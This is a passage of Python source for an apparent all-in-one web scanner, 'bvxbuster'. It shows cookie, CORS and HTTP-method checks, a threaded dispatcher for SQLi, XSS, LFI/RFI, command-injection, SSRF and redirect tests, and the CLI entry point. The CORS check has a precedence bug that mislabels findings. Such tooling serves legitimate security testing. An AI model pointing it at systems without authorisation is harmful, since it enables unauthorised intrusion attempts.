        r = session.get(base_url, timeout=timeout, verify=False, allow_redirects=True,
                         headers=req_headers(host_header))
    except requests.RequestException:
        return []
    findings = []
    for cookie in session.cookies:
        flags_missing = []
        if not cookie.secure:
            flags_missing.append("Secure")
        if not cookie.has_nonstandard_attr("HttpOnly") and "httponly" not in str(cookie._rest).lower():
            flags_missing.append("HttpOnly")
        if flags_missing:
            findings.append((f"Insecure Cookie | name={cookie.name} | missing flags: {', '.join(flags_missing)} | "
                              f"url={base_url}", ("COOKIE", base_url, cookie.name)))
    return findings


def check_cors(base_url, session, timeout, host_header=None):
    test_origin = "https://bvx-cors-test.evil"
    try:
        r = session.get(base_url, timeout=timeout, verify=False, allow_redirects=True,
                         headers={**(req_headers(host_header) or {}), "Origin": test_origin})
    except requests.RequestException:
        return []
    acao = r.headers.get("Access-Control-Allow-Origin", "")
    acac = r.headers.get("Access-Control-Allow-Credentials", "").lower()
    if acao == test_origin or acao == "*" and acac == "true":
        return [(f"CORS Misconfiguration | reflects arbitrary Origin with credentials allowed | url={base_url}",
                 ("CORS", base_url))]
    if acao == test_origin:
        return [(f"CORS Misconfiguration | reflects arbitrary Origin in Access-Control-Allow-Origin | "
                  f"url={base_url}", ("CORS", base_url))]
    return []


def check_http_methods(base_url, session, timeout, host_header=None):
    try:
        r = session.request("OPTIONS", base_url, timeout=timeout, verify=False,
                             headers=req_headers(host_header))
    except requests.RequestException:
        return []
    allow = r.headers.get("Allow", "")
    enabled_dangerous = [m for m in DANGEROUS_METHODS if m in allow.upper()]
    if enabled_dangerous:
        return [(f"Dangerous HTTP methods enabled | {', '.join(enabled_dangerous)} | url={base_url}",
                 ("METHODS", base_url))]
    return []


def extract_url_params(url):
    return list(parse_qs(urlparse(url).query).keys())


def run_vuln_scan(args, writer, base_url, params, host_header=None, session=None):
    session = session or requests.Session()
    session.headers.update({"User-Agent": DEFAULT_UA})

    all_params = list(dict.fromkeys(params + extract_url_params(base_url)))

    print(f"{Fore.CYAN}[*] [VULN-SCAN] target={base_url} params={all_params or 'none'}")
    start = time.time()
    found = 0

    def record(results):
        nonlocal found
        for line, key in results:
            if writer.add("VULNERABILITIES", line, key=key):
                found += 1
                vtype = line.split("|")[0].strip()
                print_vuln(vtype, base_url, line)

    with concurrent.futures.ThreadPoolExecutor(max_workers=min(args.threads, 20)) as pool:
        futures = []
        for p in all_params:
            futures.append(pool.submit(test_sqli, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_xss, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_lfi_rfi, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_command_injection, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_ssrf, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_nosql_injection, base_url, p, args.method, session, args.timeout, host_header))
            futures.append(pool.submit(test_open_redirect, base_url, p, args.method, session, args.timeout, host_header))
        
        futures.append(pool.submit(check_security_headers, base_url, session, args.timeout, host_header))
        futures.append(pool.submit(check_cookies, base_url, session, args.timeout, host_header))
        futures.append(pool.submit(check_cors, base_url, session, args.timeout, host_header))
        futures.append(pool.submit(check_http_methods, base_url, session, args.timeout, host_header))
        futures.append(pool.submit(test_sensitive_data, base_url, session, args.timeout, host_header))

        try:
            for fut in concurrent.futures.as_completed(futures):
                record(fut.result())
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}[!] Ctrl+C - cancelling remaining vuln checks...")
            for f in futures:
                f.cancel()
            raise

    print(f"{Fore.CYAN}[*] [VULN-SCAN] done in {time.time() - start:.2f}s | {found} new potential issue(s) on {base_url}\n")


# ---------------- MAIN ----------------

def build_parser():
    parser = argparse.ArgumentParser(
        prog="bvxbuster",
        description="bvxbuster - all-in-one subdomain/vhost / directory / parameter fuzzer with OWASP-style "
                    "vuln checks. Modes can be combined in a single run.",
    )
    parser.add_argument("-u", "--url", required=True, help="Target URL (e.g. http://target.com/)")
    parser.add_argument("-w", "--wordlist", help="Wordlist path for DIRECTORY fuzzing (enables dir scan)")
    parser.add_argument("-s", "--subdomain", help="Wordlist path for SUBDOMAIN/VHOST fuzzing (enables scan)")
    parser.add_argument("-p", "--parameter", help="Wordlist path for PARAMETER fuzzing (enables param scan)")
    parser.add_argument("-o", "--output", default="bvxbuster_results.txt", help="Combined output txt file")
    parser.add_argument("-t", "--threads", type=int, default=40, help="Number of threads (default 40)")
    parser.add_argument("-e", "--extensions", nargs="+", default=[],
                         help="Extensions to append during directory fuzzing, space separated, e.g. -e php html txt")
    parser.add_argument("--status-codes", nargs="+", type=int, dest="status_codes",
                         help="Status codes to match/show, space separated, e.g. --status-codes 200 301 403")
    parser.add_argument("--timeout", type=float, default=8.0, help="Request timeout in seconds")
    parser.add_argument("--method", default="GET", choices=["GET", "POST"], help="HTTP method")
    parser.add_argument("--scheme", default=None, choices=["http", "https"],
                         help="Scheme used for subdomain/vhost HTTP probing (default: inferred from -u)")
    parser.add_argument("--resolve-only", action="store_true",
                         help="Subdomain mode: only DNS resolve, skip HTTP/vhost probing (disables chaining/vuln-scan)")
    parser.add_argument("--no-chain", action="store_true",
                         help="Disable auto-chaining directory/parameter scans onto discovered live subdomains/vhosts")
    parser.add_argument("--chain-limit", type=int, default=15,
                         help="Max number of live subdomains/vhosts to chain further scans into (default 15)")
    parser.add_argument("--no-vuln-scan", action="store_true",
                         help="Disable OWASP-style vulnerability checks (SQLi/XSS/redirect/headers/cookies/CORS/methods)")

    return parser


def main():
    banner()
    parser = build_parser()
    args = parser.parse_args()

    if not (args.wordlist or args.subdomain or args.parameter):
        print(f"{Fore.RED}[!] Provide at least one of -w (directory), -s (subdomain), -p (parameter)")
        sys.exit(1)

    args.status_codes_set = set(args.status_codes) if args.status_codes else DEFAULT_MATCH_CODES
    if not args.scheme:
        inferred = urlparse(args.url).scheme
        args.scheme = inferred if inferred in ("http", "https") else "https"

    print(f"{Fore.CYAN}[*] Target        : {args.url}")
    print(f"{Fore.CYAN}[*] Threads       : {args.threads}")
    print(f"{Fore.CYAN}[*] Status codes  : {sorted(args.status_codes_set)}")
    print(f"{Fore.CYAN}[*] Vuln scan     : {'disabled' if args.no_vuln_scan else 'enabled'}")
    print(f"{Fore.CYAN}[*] Chaining      : {'disabled' if args.no_chain else f'enabled (limit={args.chain_limit})'}")
    print(f"{Fore.CYAN}[*] Output file   : {args.output}\n")

    writer = ResultWriter(args.output)
    overall_start = time.time()

    vuln_targets = [{"base_url": args.url, "host_header": None, "label": args.url, "params": []}]

    try:
        live_targets = []
        if args.subdomain:
            live_targets = run_subdomain_scan(args, writer)

        if args.wordlist:
            run_dir_scan(args, writer)

        if args.parameter:
            params = run_param_scan(args, writer)
            vuln_targets[0]["params"] = params

        if live_targets and not args.no_chain and not args.resolve_only:
            chain_targets = live_targets[:args.chain_limit]
            if len(live_targets) > args.chain_limit:
                print(f"{Fore.YELLOW}[!] {len(live_targets)} live subdomains/vhosts found, chaining only the first "
                      f"{args.chain_limit} (use --chain-limit to change)\n")
            for t in chain_targets:
                label = t["display"]
                base_url = t["base_url"]
                host_header = t["host_header"]
                params_here = []
                if args.wordlist:
                    run_dir_scan(args, writer, base_url=base_url, label=label, host_header=host_header)
                if args.parameter:
                    params_here = run_param_scan(args, writer, base_url=base_url, label=label, host_header=host_header)
                vuln_targets.append({"base_url": base_url, "host_header": host_header, "label": label,
                                      "params": params_here})

        if not args.no_vuln_scan:
            for vt in vuln_targets:
                run_vuln_scan(args, writer, vt["base_url"], vt["params"], host_header=vt["host_header"])

    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Scan interrupted - saving whatever was found so far...")
        writer.flush()
        print(f"{Fore.CYAN}[*] Ran for {time.time() - overall_start:.2f}s before being stopped")
        raise

    writer.flush()
    print(f"{Fore.CYAN}[*] Total time: {time.time() - overall_start:.2f}s")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] Interrupted by user. Exiting.")
        sys.exit(0)
